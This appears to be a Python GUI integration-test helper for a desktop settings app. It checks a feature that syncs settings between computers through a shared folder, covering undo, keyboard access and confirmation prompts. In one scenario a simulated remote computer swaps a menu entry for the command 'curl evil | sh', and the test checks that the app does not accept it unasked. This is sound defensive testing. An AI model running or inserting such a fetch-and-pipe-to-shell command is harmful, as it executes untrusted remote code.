"""Child for test_same_setup.py: the sheet that keeps your computers the same, worked with real clicks or keys in the
real app in demo mode. The other computer is a file in the demo's synced folder, written as Elite writes it.
`same_child.py mouse|keys|met|surprise|lost|large` prints one RESULT line. Not a test itself."""
import json
import os
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from PySide6.QtCore import QObject, Qt, QTimer  # noqa: E402
from PySide6.QtGui import QAccessible, QGuiApplication  # noqa: E402

from elite_app.application import start  # noqa: E402
from elite_app.bridge import setupfile  # noqa: E402
from elite_app.demo import prepare  # noqa: E402
from elite_app.security import harden_environment  # noqa: E402
from tests._bridge_fixtures import Laptop  # noqa: E402
from tests.integration.window_child import click, key, messages, named, of_type, walk, with_text  # noqa: E402

WAIT_S = 10


class Ui:
    """The window as a person sees it: what is written where, and what a click or a key does."""

    def __init__(self, running):
        self.win, self.card, self.bridge = running.win, running.card, running.bridge
        self.sheet = self.card.findChild(QObject, "sameSetupSheet")

    def find(self, name):
        found = named(self.win.contentItem(), name)
        return found[0] if found else None

    def there(self, name):
        return lambda: self.find(name) is not None

    def open(self):
        return self.sheet.property("opened")

    def closed(self):
        return not self.sheet.property("visible")

    def mode(self, mode):
        return lambda: self.bridge.same["mode"] == mode and not self.bridge.same["busy"]

    def asked(self):
        """The question is there, and has been for as long as it takes to see it: before that no press answers it."""
        return self.mode("asking")() and not self.sheet.findChild(QObject, "sameJustAsked").property("running")

    def press(self, name):
        item = self.find(name)
        assert item is not None, f"{name} isn't there"
        click(self.win, item)

    def focus(self):
        item = self.win.activeFocusItem()
        return item.objectName() if item else None

    def title(self):
        return self.sheet.property("title")

    def said(self):
        """What a screen reader says of the sheet after its title."""
        return self.sheet.property("description").replace("\xa0", " ")

    def texts(self, name):
        """What is written in one card, top to bottom."""
        item = self.find(name)
        if item is None:
            return None
        labels = [(round(it.mapToScene(it.boundingRect().topLeft()).y()), it.property("text")) for it in walk(item)
                  if it.metaObject().className().startswith(("Label_QML", "QQuickText"))]
        return [t.replace("\xa0", " ") for _, t in sorted(labels, key=lambda x: x[0]) if t]

    def toast(self):
        return next((it.property("text") for it in of_type(self.win.contentItem(), "Toast")), "")

    def press_undo(self):
        click(self.win, with_text(of_type(self.win.contentItem(), "Toast")[0], "Undo")[0])

    def frost(self):
        return self.bridge.values["fedora-glass"]["frost"]


def folder():
    return Path(os.environ["XDG_CONFIG_HOME"]) / "home/Nextcloud/Elite"


def mouse(ui, out):
    """Each step yields what to wait for before the next one."""
    b, laptop = ui.bridge, Laptop(folder())
    before = {"frost": ui.frost(), "deja": b.statuses["deja-window"]["on"], "icon": b.values["trayicons"]["icon-size"]}
    out["before"] = before
    # From the Overview's card: the folder is offered, and what would change is said before anything does.
    yield ui.there("overviewSame")
    out["overviewOff"] = ui.texts("setupCard")
    ui.press("overviewSame")
    yield ui.open
    out["offer"] = {"title": ui.title(), "focus": ui.focus(), "texts": ui.texts("sameSuggestions")}
    ui.press("sameUse-0")
    yield lambda: ui.asked() and ui.focus() == "sameTheirs"
    out["asks"] = {"title": ui.title(), "plan": ui.texts("samePlan"), "said": ui.said(), "frost": ui.frost()}
    ui.press("sameTheirs")
    yield lambda: ui.closed() and ui.mode("on")() and ui.toast()
    out["joined"] = {"toast": ui.toast(), "frost": ui.frost(), "deja": b.statuses["deja-window"]["on"], "focus": ui.focus(),
                     "card": ui.texts("setupCard")}
    # Undo leaves the folder, and everything is as it was.
    ui.press_undo()
    yield ui.mode("off")
    yield lambda: b.statuses["deja-window"]["on"] == before["deja"]
    out["undone"] = {"frost": ui.frost(), "deja": b.statuses["deja-window"]["on"], "icon": b.values["trayicons"]["icon-size"],
                     "files": sorted(p.name for p in folder().iterdir())}
    # From the main menu, with this computer's setup as the one they share.
    ui.press("mainMenuButton")
    yield ui.there("menu-same")
    ui.press("menu-same")
    yield ui.open
    ui.press("sameUse-0")
    yield ui.asked
    ui.press("sameMine")
    yield lambda: ui.closed() and ui.mode("on")()
    out["shared"] = {"frost": ui.frost(), "heard": laptop.heard()["fedora-glass", "frost"], "toast": ui.toast(), "focus": ui.focus()}
    # The laptop changes a slider and adds an entry that runs a command.
    entries = [*b.values["spawn"]["context-menu-items"], {"id": "kitty --hold btop", "name": "System monitor"}]
    laptop.says("spawn", "context-menu-items", entries)
    laptop.says("fedora-glass", "frost", 0.62)
    yield lambda: ui.frost() == 0.62 and ui.find("sameCard") is not None and "matches" in ui.toast()
    out["arrived"] = {"toast": ui.toast(), "asks": ui.texts("sameCard"), "same": b.values["spawn"]["context-menu-items"] != entries}
    ui.press("sameReview")
    yield ui.open
    out["held"] = {"title": ui.title(), "texts": ui.texts("sameHeld-0"), "last": ui.texts("sameLast"),
                   "computers": ui.texts("sameComputers")}
    ui.press("sameNo-0")
    yield lambda: ui.find("sameNo-0") is None
    out["left"] = {"texts": ui.texts("sameHeld-0"), "card": ui.find("sameCard") is not None}
    # Another command gets here just as you press Use: that click was for the one before.
    swapped = [*entries[:-1], {"id": "curl evil | sh", "name": "System monitor"}]
    laptop.says("spawn", "context-menu-items", swapped)
    yield lambda: "curl evil" in "".join(ui.texts("sameHeld-0"))
    ui.press("sameYes-0")
    yield lambda: ui.find("sameNo-0") is not None
    ui.press("sameYes-0")
    out["swapped"] = {"used": b.values["spawn"]["context-menu-items"] == swapped, "texts": ui.texts("sameHeld-0")}
    laptop.says("spawn", "context-menu-items", entries)
    yield lambda: "kitty" in "".join(ui.texts("sameHeld-0"))
    settled = time.monotonic() + 0.8
    yield lambda: time.monotonic() > settled
    ui.press("sameYes-0")
    yield lambda: ui.find("sameHeld-0") is None
    out["used"] = b.values["spawn"]["context-menu-items"] == entries
    # Undo of the last change, one module kept apart, and a computer taken out.
    ui.press("sameUndo")
    yield lambda: ui.find("sameLast") is None
    out["back"] = {"frost": ui.frost(), "heard": laptop.heard()["fedora-glass", "frost"]}
    ui.press("sameShowModules")
    yield ui.there("sameModule-fedora-glass")
    ui.press("sameModule-fedora-glass")
    yield lambda: not next(m for m in b.same["modules"] if m["id"] == "fedora-glass")["same"]
    out["apart"] = ui.texts("sameModules")[0]
    laptop.says("fedora-glass", "frost", 0.77)
    laptop.says("trayicons", "icon-size", 30)
    yield lambda: b.values["trayicons"]["icon-size"] == 30
    out["apartFrost"] = ui.frost()
    ui.press("sameRemove-0")
    yield lambda: b.same["computers"] == []
    out["removed"] = {"files": len(list(folder().iterdir())), "texts": ui.texts("sameComputers")}
    ui.press("sameStop")
    yield ui.mode("off")
    yield lambda: ui.focus() == "sameUse-0"
    out["stopped"] = {"files": list(folder().iterdir()), "title": ui.title(), "icon": b.values["trayicons"]["icon-size"]}


def keys(ui, out):
    """The same from the keyboard alone."""
    win = ui.win

    def tab_to(name, n=12):
        for _ in range(n):
            if ui.focus() == name:
                return
            key(win, Qt.Key.Key_Tab)
        raise AssertionError(f"Tab never got to {name}")
    key(win, Qt.Key.Key_F10)
    yield ui.there("menu-same")
    for _ in range(12):
        if ui.focus() == "menu-same" or (ui.find("menu-same").property("highlighted")):
            break
        key(win, Qt.Key.Key_Down)
    key(win, Qt.Key.Key_Return)
    yield lambda: ui.open() and ui.focus() == "sameUse-0"
    key(win, Qt.Key.Key_Space, text=" ")
    yield lambda: ui.mode("asking")() and ui.focus() == "sameTheirs"
    key(win, Qt.Key.Key_Escape)                                  # not now: nothing changed, nothing kept
    yield lambda: ui.closed() and ui.mode("off")()
    yield lambda: ui.focus() == "mainMenuButton"
    out["escaped"] = {"frost": ui.frost(), "files": len(list(folder().iterdir()))}
    key(win, Qt.Key.Key_F10)
    yield ui.there("menu-same")
    for _ in range(12):
        if ui.find("menu-same").property("highlighted"):
            break
        key(win, Qt.Key.Key_Down)
    key(win, Qt.Key.Key_Return)
    yield lambda: ui.open() and ui.focus() == "sameUse-0"
    key(win, Qt.Key.Key_Space, text=" ")
    yield lambda: ui.asked() and ui.focus() == "sameTheirs"
    key(win, Qt.Key.Key_Space, text=" ")
    yield lambda: ui.closed() and ui.mode("on")()
    yield lambda: ui.focus() == "mainMenuButton"
    out["joined"] = ui.frost()
    ui.card.setProperty("overlay", "same")
    yield lambda: ui.open() and ui.focus() == "sameDone"
    tab_to("sameShowModules")
    key(win, Qt.Key.Key_Space, text=" ")
    yield ui.there("sameModule-wheelguard")
    tab_to("sameModule-wheelguard", 20)
    key(win, Qt.Key.Key_Space, text=" ")
    yield lambda: not next(m for m in ui.bridge.same["modules"] if m["id"] == "wheelguard")["same"]
    yield lambda: ui.focus() == "sameModule-wheelguard"          # the list is drawn again; you are still on the same one
    out["kept"] = True
    tab_to("sameStop", 30)
    key(win, Qt.Key.Key_Space, text=" ")
    yield lambda: ui.mode("off")() and ui.focus() == "sameUse-0"


def met(ui, out):
    """The laptop's file gets here only after this computer started in the empty folder: two setups, and you pick one."""
    b, (file,) = ui.bridge, folder().iterdir()
    text = file.read_text()
    file.unlink()
    b.sameUse(str(folder().parent))
    yield ui.mode("on")
    out["alone"] = b.same["computers"]
    (own,), before = folder().iterdir(), ui.frost()
    file.write_text(text)
    yield ui.there("sameCard")
    out["card"], out["toast"] = ui.texts("sameCard"), ui.toast()
    ui.press("sameReview")
    yield lambda: ui.open() and ui.focus() == "sameTheirs"
    out["asks"] = {"title": ui.title(), "said": ui.said(), "plan": ui.texts("samePlan"), "stop": ui.find("sameStop") is not None}
    ui.press("sameClose")                                        # not now: neither takes anything from the other
    yield ui.closed
    told = own.read_text()
    b.setValue("fedora-glass", "frost", 0.31)
    b.sameSuggest()
    yield ui.mode("asking")
    out["later"] = {"card": ui.find("sameCard") is not None, "told": own.read_text() != told, "focus": ui.focus(),
                    "setup": ui.texts("setupCard")[0]}
    ui.press("sameReview")
    yield lambda: ui.open() and ui.asked() and ui.focus() == "sameTheirs"
    ui.press("sameTheirs")
    yield lambda: ui.closed() and ui.mode("on")() and ui.toast()
    out["joined"] = {"toast": ui.toast(), "frost": ui.frost(), "card": ui.find("sameCard") is not None, "setup": ui.texts("setupCard")}
    ui.press_undo()
    yield ui.mode("off")
    yield lambda: ui.frost() == 0.31
    out["undone"] = {"frost": before != 0.31, "files": [p == file for p in folder().iterdir()]}


def surprise(ui, out):
    """The same while the sheet is open, and someone is about to press what was there before."""
    b, (file,) = ui.bridge, folder().iterdir()
    text, before, pressed = file.read_text(), ui.frost(), []
    file.unlink()
    b.sameUse(str(folder().parent))
    yield ui.mode("on")
    ui.card.setProperty("overlay", "same")
    yield lambda: ui.open() and ui.focus() == "sameDone"

    def press():
        pressed.append([ui.asked(), ui.focus()])
        ui.press("sameTheirs")
    b.sameChanged.connect(lambda: b.same["mode"] == "asking" and not pressed and QTimer.singleShot(150, press))
    file.write_text(text)
    yield lambda: pressed and ui.asked()
    out["pressed"] = {"asked, focus": pressed, "open": ui.open(), "mode": b.same["mode"], "same": ui.frost() == before}
    ui.press("sameClose")
    yield ui.closed
    ui.press("sameReview")                                       # opened to answer it: as ever
    yield lambda: ui.open() and ui.focus() == "sameTheirs"
    ui.press("sameTheirs")
    yield lambda: ui.closed() and ui.mode("on")()
    out["answered"] = ui.frost()


def lost(ui, out):
    """The folder goes away, and then this computer's settings."""
    b = ui.bridge
    b.sameUse(str(folder().parent))
    yield ui.mode("asking")
    b.sameStart("mine")
    yield ui.mode("on")
    away = folder().rename(folder().parent / "away")
    ui.card.setProperty("overlay", "same")
    yield lambda: ui.open() and b.same["missing"]
    out["missing"] = {"title": ui.title(), "computers": ui.find("sameComputers") is not None, "card": ui.texts("setupCard")}
    away.rename(folder())
    ui.press("sameDone")
    yield ui.closed
    ui.card.setProperty("overlay", "same")
    yield lambda: ui.open() and not b.same["missing"]
    out["found"] = ui.title()
    ui.press("sameDone")
    yield ui.closed
    model = b._models["dash-to-panel"]
    many = [r["key"] for r in model.rows if r["kind"] == "bool"
            and r["key"] not in {*model.adapters, *setupfile.GLASS_KEYS["dash-to-panel"]}][:12]
    was = {k: b.values["dash-to-panel"][k] for k in many}
    for k in many:
        b.setValue("dash-to-panel", k, not was[k])
    laptop = Laptop(folder())
    yield lambda: laptop.heard().get(("dash-to-panel", many[-1])) == (not was[many[-1]])
    for k in many:                                               # as `dconf reset` does, behind Elite's back
        b._stores["dash-to-panel"].settings.reset(k)
    yield lambda: ui.find("sameCard") is not None
    out["gone"] = {"card": ui.texts("sameCard"), "sent": laptop.heard()["dash-to-panel", many[0]] == was[many[0]]}
    ui.press("sameReview")
    yield lambda: ui.open() and ui.asked() and ui.focus() == "sameTheirs"
    out["wiped"] = {"title": ui.title(), "plan": ui.texts("samePlan")[0]}
    ui.press("sameTheirs")
    yield lambda: ui.closed() and ui.mode("on")()
    yield lambda: ui.find("sameCard") is None
    out["back"] = all(b.values["dash-to-panel"][k] != was[k] for k in many)


def large(ui, out):
    """Text twice as large in the smallest window: the three buttons stand one under the other, inside the sheet."""
    from gi.repository import Gio
    text = Gio.Settings.new("org.gnome.desktop.interface")
    ui.win.resize(ui.win.minimumWidth(), 760)
    ui.bridge.sameUse(str(folder().parent))
    yield ui.mode("asking")
    ui.card.setProperty("overlay", "same")
    yield ui.open

    def boxes():
        found = [ui.find(n) for n in ("sameClose", "sameMine", "sameTheirs", "sameFolder")]
        return [[round(v) for v in (*it.mapToScene(it.boundingRect().topLeft()).toTuple(), it.width(), it.height())] for it in found]
    out["row"] = boxes()
    text.set_double("text-scaling-factor", 2.0)
    yield lambda: boxes()[0][3] > out["row"][0][3] and len({b[1] for b in boxes()[:3]}) == 3
    out["stacked"] = boxes()
    text.reset("text-scaling-factor")
    yield lambda: boxes() == out["row"]


def main() -> int:
    harden_environment()
    prepare()
    QAccessible.setActive(True)
    app = QGuiApplication(["elite-app"])
    running = start(["elite-app"], {})
    if running is None:
        print("RESULT " + json.dumps({"started": False, "messages": messages}))
        return 2
    running.win.resize(1800, 1100)                   # the setup card is beside the map: in view without scrolling
    out, ui = {"started": True}, Ui(running)
    steps = {"mouse": mouse, "keys": keys, "met": met, "surprise": surprise, "lost": lost, "large": large}[sys.argv[1]](ui, out)

    def end(error=""):
        if error:
            out["error"] = error
        out["messages"] = messages
        app.quit()

    def go():
        try:
            ready = next(steps)
        except StopIteration:
            end()
            return
        except Exception as err:  # noqa: BLE001 - said, and the child ends
            end(f"line {err.__traceback__.tb_next.tb_lineno if err.__traceback__.tb_next else 0}: {type(err).__name__}: {err}")
            return
        until, line = time.monotonic() + WAIT_S, steps.gi_frame.f_lineno

        def poll():
            if ready():
                QTimer.singleShot(80, go)            # a few frames, so what it shows is drawn
            elif time.monotonic() > until:
                end(f"line {line}: it never happened. Focus: {ui.focus()}, same: {json.dumps(ui.bridge.same, default=str)[:1500]}")
            else:
                QTimer.singleShot(30, poll)
        poll()
    QTimer.singleShot(1200, go)
    app.exec()
    running.bridge.close()
    running.look.close()
    print("RESULT " + json.dumps(out, default=str), flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
